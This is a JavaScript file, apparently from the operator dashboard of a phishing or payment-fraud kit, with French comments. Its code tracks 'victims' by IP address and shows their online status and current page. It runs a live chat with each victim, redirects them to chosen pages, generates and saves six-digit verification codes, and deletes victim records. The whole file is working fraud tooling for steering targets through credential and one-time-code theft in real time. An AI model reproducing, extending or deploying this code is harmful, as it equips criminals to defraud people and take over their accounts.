/* user-client.js — rafraîchissement de la page dossier (panneau) */
(function () {
  'use strict';
  var ipEl = document.getElementById('removeBtn');
  if (!ipEl) return;
  var ip = (new URLSearchParams(location.search)).get('ip') || '';
  var row = ipEl.dataset.id;
  var countdown = 4;

  function refresh() {
    fetch('getuserdata.php?ip=' + encodeURIComponent(ip))
      .then(function (r) { return r.json(); })
      .then(function (d) {
        if (!d) return;
        document.getElementById('statusBadge').innerHTML = d.online
          ? '<span class="status-pill online">Online &rarr; ' + d.page + '</span>'
          : '<span class="status-pill offline">Offline &rarr; ' + d.page + '</span>';
        document.getElementById('resultArea').innerHTML = d.results || '<span class="text-muted">No data yet</span>';
        document.getElementById('controls').innerHTML = d.controls || '';
      })
      .catch(function () {});
  }
  setInterval(function () { if (--countdown <= 0) { countdown = 4; refresh(); } }, 1000);

  function loadChat() {
    fetch('/checkout/maxx.php?ajax=chat&a=list&ip=' + encodeURIComponent(ip))
      .then(function (r) { return r.json(); })
      .then(function (d) {
        var box = document.getElementById('chatBox');
        box.innerHTML = (d.list || []).map(function (m) {
          var cls = m.f === 'admin' ? 'bg-primary' : 'bg-secondary';
          var who = m.f === 'admin' ? 'you' : 'victim';
          var txt = String(m.t || '[image]').replace(/</g, '&lt;');
          return '<div class="small mb-1"><span class="badge ' + cls + '">' + who + '</span> ' + txt + '</div>';
        }).join('') || '<span class="text-muted small">aucun message</span>';
        box.scrollTop = box.scrollHeight;
      })
      .catch(function () {});
  }
  setInterval(loadChat, 5000); loadChat();

  document.addEventListener('click', function (e) {
    var to = e.target.closest('[data-to]');
    if (to) {
      fetch('to.php', {
        method: 'POST',
        headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
        body: 'ip=' + encodeURIComponent(to.dataset.ip) + '&to=' + encodeURIComponent(to.dataset.to),
      });
      return;
    }
    var gen = e.target.closest('[data-gen]');
    if (gen) document.getElementById(gen.dataset.gen).value = String(Math.floor(100000 + Math.random() * 900000));
    var genn = e.target.closest('[data-gennum]');
    if (genn) document.getElementById(genn.dataset.gennum).value = String(Math.floor(1 + Math.random() * 9));
    var del = e.target.closest('#removeBtn');
    if (del && confirm('Delete this victim?')) {
      fetch('removerow.php', {
        method: 'POST',
        headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
        body: 'id=' + del.dataset.id,
      }).then(function () { location.href = 'victims.php'; });
    }
  });

  function saveCodes(sendTo) {
    var body = 'rowid=' + encodeURIComponent(row)
      + '&code=' + encodeURIComponent(document.getElementById('mcode').value)
      + '&code2=' + encodeURIComponent(document.getElementById('mcode2').value)
      + '&code3=' + encodeURIComponent(document.getElementById('mnum').value);
    fetch('editrow.php', {
      method: 'POST',
      headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
      body: body,
    }).then(function () {
      var msg = document.getElementById('codesMsg');
      if (msg) msg.textContent = 'Saved ✔';
      if (sendTo) {
        var btn = document.querySelector('[data-to="' + sendTo + '"]');
        if (btn) btn.click();
      }
    });
  }

  document.addEventListener('click', function (e) {
    if (e.target.closest('#saveCodes')) saveCodes();
    var s = e.target.closest('[data-save-send]');
    if (s) saveCodes(s.dataset.saveSend);
  });
})();
